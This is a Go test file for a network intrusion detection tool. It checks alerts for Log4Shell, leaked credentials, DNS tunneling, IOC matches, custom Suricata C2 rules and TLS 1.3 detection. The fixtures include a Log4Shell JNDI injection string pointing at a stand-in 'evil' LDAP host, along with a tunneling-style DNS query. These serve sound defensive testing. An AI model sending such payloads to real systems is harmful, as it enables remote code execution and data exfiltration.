package cmd

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/loudmumble/lamprey/pkg/alert"
	"github.com/loudmumble/lamprey/pkg/capture"
	"github.com/loudmumble/lamprey/pkg/dissector"
	"github.com/loudmumble/lamprey/pkg/stream"
)

func livePkt(payload string) *capture.ParsedPacket {
	return &capture.ParsedPacket{
		IP:      &capture.IPHeader{Version: 4, SrcIP: "10.0.0.5", DstIP: "10.0.0.9", Protocol: capture.ProtoTCP, TTL: 64},
		TCP:     &capture.TCPHeader{SrcPort: 50000, DstPort: 80, DataOffset: 5, Flags: capture.TCPPsh | capture.TCPAck},
		Payload: []byte(payload),
	}
}

func TestLiveEngineDetectsAndAlerts(t *testing.T) {
	var buf bytes.Buffer
	sink := &alert.WriterSink{W: &buf, Format: "jsonl"}
	eng, err := newLiveEngine([]alert.Sink{sink}, "", 2.0)
	if err != nil {
		t.Fatal(err)
	}

	// IDS hit (Log4Shell) + credential in one packet.
	_, events := eng.process(livePkt("GET /?x=${jndi:ldap://evil} HTTP/1.1\r\npassword=SuperSecret123\r\n"))
	cats := map[string]bool{}
	for _, e := range events {
		cats[e.Category] = true
	}
	if !cats["ids"] {
		t.Errorf("expected an IDS event, got %+v", events)
	}
	if !cats["credential"] {
		t.Errorf("expected a credential event, got %+v", events)
	}
	if lines := strings.Count(buf.String(), "\n"); lines != len(events) {
		t.Errorf("sink lines (%d) != events (%d)", lines, len(events))
	}
}

func TestLiveEngineDNSTunneling(t *testing.T) {
	eng, _ := newLiveEngine(nil, "", 2.0)
	name := "k7x2m9q4z1p8w3r6t5y0n2v8b4h7j3l9aq2ws5ed8rf4tg.tunnel.example.com"
	q := []byte{0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0}
	for _, label := range strings.Split(name, ".") {
		q = append(q, byte(len(label)))
		q = append(q, []byte(label)...)
	}
	q = append(q, 0x00, 0x00, 0x10, 0x00, 0x01)
	pkt := &capture.ParsedPacket{
		IP:      &capture.IPHeader{Version: 4, SrcIP: "10.0.0.5", DstIP: "8.8.8.8", Protocol: capture.ProtoUDP},
		UDP:     &capture.UDPHeader{SrcPort: 40000, DstPort: 53},
		Payload: q,
	}
	_, events := eng.process(pkt)
	found := false
	for _, e := range events {
		if e.Category == "dns" {
			found = true
		}
	}
	if !found {
		t.Errorf("expected a DNS tunneling event, got %+v", events)
	}
}

func TestBuildAlertSinksEmpty(t *testing.T) {
	sinks, cleanup, err := buildAlertSinks("", "jsonl", "")
	if err != nil {
		t.Fatal(err)
	}
	defer cleanup()
	if len(sinks) != 0 {
		t.Errorf("expected no sinks, got %d", len(sinks))
	}
}

func TestLiveEngineNoDuplicateOnTCPFlush(t *testing.T) {
	eng, err := newLiveEngine(nil, "", 2.0)
	if err != nil {
		t.Fatal(err)
	}
	pkt := livePkt("password=SuperSecret123\r\n")
	pkt.TCP.SeqNum = 1
	_, immediate := eng.process(pkt)
	if len(immediate) != 1 || immediate[0].Category != "credential" {
		t.Fatalf("expected 1 immediate credential alert, got %+v", immediate)
	}
	flushed := eng.flush()
	for _, ev := range flushed {
		if ev.Category == "credential" {
			t.Errorf("duplicate credential alert emitted on TCP stream flush: %+v", ev)
		}
	}
}

func TestLiveEngineIOCAndSuricata(t *testing.T) {
	dir := t.TempDir()
	iocPath := filepath.Join(dir, "iocs.txt")
	if err := os.WriteFile(iocPath, []byte("10.0.0.9\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	suriPath := filepath.Join(dir, "suri.rules")
	if err := os.WriteFile(suriPath, []byte(`alert tcp any any -> any 80 (msg:"Custom C2"; pcre:"/beacon_[0-9]+/"; sid:9001;)`), 0o600); err != nil {
		t.Fatal(err)
	}
	eng, err := newLiveEngineWithOpts(nil, liveEngineOptions{
		SuricataFile: suriPath,
		IOCFile:      iocPath,
	})
	if err != nil {
		t.Fatal(err)
	}
	_, events := eng.process(livePkt("GET /beacon_42 HTTP/1.1\r\n"))
	gotIOC, gotSuri := false, false
	for _, ev := range events {
		if ev.Category == "ioc" && strings.Contains(ev.Name, "10.0.0.9") {
			gotIOC = true
		}
		if ev.Category == "ids" && ev.Name == "Custom C2" {
			gotSuri = true
		}
	}
	if !gotIOC || !gotSuri {
		t.Errorf("expected both IOC and Suricata alerts, gotIOC=%v gotSuri=%v events=%+v", gotIOC, gotSuri, events)
	}
}

func TestRulesValidateSuricataRejectsBadPCRE(t *testing.T) {
	dir := t.TempDir()
	badPath := filepath.Join(dir, "bad.rules")
	if err := os.WriteFile(badPath, []byte(`alert tcp any any -> any any (msg:"bad"; pcre:"/[unclosed/"; sid:1;)`), 0o600); err != nil {
		t.Fatal(err)
	}
	resetCmdFlags()
	rootCmd.SetArgs([]string{"rules", "validate", "--suricata", badPath})
	if err := rootCmd.Execute(); err == nil {
		t.Fatal("expected rules validate --suricata to reject invalid PCRE")
	}
}

func TestStreamFeedPacketsWithEngineBroadcastsAlerts(t *testing.T) {
	srv := stream.NewStreamServer("127.0.0.1", 0)
	diss := dissector.NewProtocolDissector(true)
	eng, err := newLiveEngine(nil, "", 2.0)
	if err != nil {
		t.Fatal(err)
	}
	feedPacketsWithEngine(srv, diss, eng, []*capture.ParsedPacket{
		livePkt("GET /?x=${jndi:ldap://evil} HTTP/1.1\r\n"),
	})
	msgs := srv.GetMessageLog(0)
	gotPacket, gotAlert, gotSummary := false, false, false
	for _, m := range msgs {
		switch m.Event {
		case "packet":
			gotPacket = true
		case "alert":
			gotAlert = true
		case "summary":
			gotSummary = true
		}
	}
	if !gotPacket || !gotAlert || !gotSummary {
		t.Errorf("expected packet+alert+summary events, got packet=%v alert=%v summary=%v", gotPacket, gotAlert, gotSummary)
	}
}

func TestAnalyzeTLS13VersionAndConfigWithoutMaxPackets(t *testing.T) {
	// Build a minimal TLS 1.3 ClientHello (legacy 0x0303 + supported_versions extension 0x002b = 0x0304).
	extSV := []byte{0x00, 0x2b, 0x00, 0x03, 0x02, 0x03, 0x04}
	body := []byte{
		0x03, 0x03, // legacy version TLS 1.2
	}
	body = append(body, make([]byte, 32)...) // random
	body = append(body, 0x00)                // session id len
	body = append(body, 0x00, 0x02, 0x13, 0x01) // cipher suites: TLS_AES_128_GCM_SHA256
	body = append(body, 0x01, 0x00)             // compression methods
	body = append(body, byte(len(extSV)>>8), byte(len(extSV)))
	body = append(body, extSV...)

	hs := append([]byte{0x01, 0x00, byte(len(body) >> 8), byte(len(body))}, body...)
	rec := append([]byte{0x16, 0x03, 0x01, byte(len(hs) >> 8), byte(len(hs))}, hs...)

	pcapPath := writeTempPcap(t, buildRawPacket(50000, 443, rec))
	cfgPath := filepath.Join(t.TempDir(), "cfg.yaml")
	if err := os.WriteFile(cfgPath, []byte("output_format: json\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	resetCmdFlags()
	var out bytes.Buffer
	rootCmd.SetOut(&out)
	rootCmd.SetErr(&bytes.Buffer{})
	rootCmd.SetArgs([]string{"analyze", pcapPath, "--config", cfgPath})
	if err := rootCmd.Execute(); err != nil {
		t.Fatalf("analyze failed: %v", err)
	}
	var parsed map[string]interface{}
	if err := json.Unmarshal(out.Bytes(), &parsed); err != nil {
		t.Fatalf("invalid json: %v", err)
	}
	if !strings.Contains(out.String(), `"TLS 1.3"`) {
		t.Errorf("expected TLS 1.3 in analyze output, got:\n%s", out.String())
	}
}
